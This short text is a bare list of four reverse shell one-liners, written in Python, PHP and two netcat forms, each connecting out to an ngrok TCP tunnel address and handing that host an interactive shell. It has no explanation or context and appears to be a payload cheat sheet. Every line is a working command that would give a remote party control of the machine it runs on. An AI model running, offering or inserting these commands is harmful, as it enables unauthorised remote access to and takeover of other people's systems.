python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("0.tcp.ap.ngrok.io",15678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'

php -r '$sock=fsockopen("0.tcp.ap.ngrok.io",18964);`sh <&3 >&3 2>&3`;'

nc 0.tcp.ap.ngrok.io 15678 -e sh

nc -c sh 0.tcp.ap.ngrok.io 15678

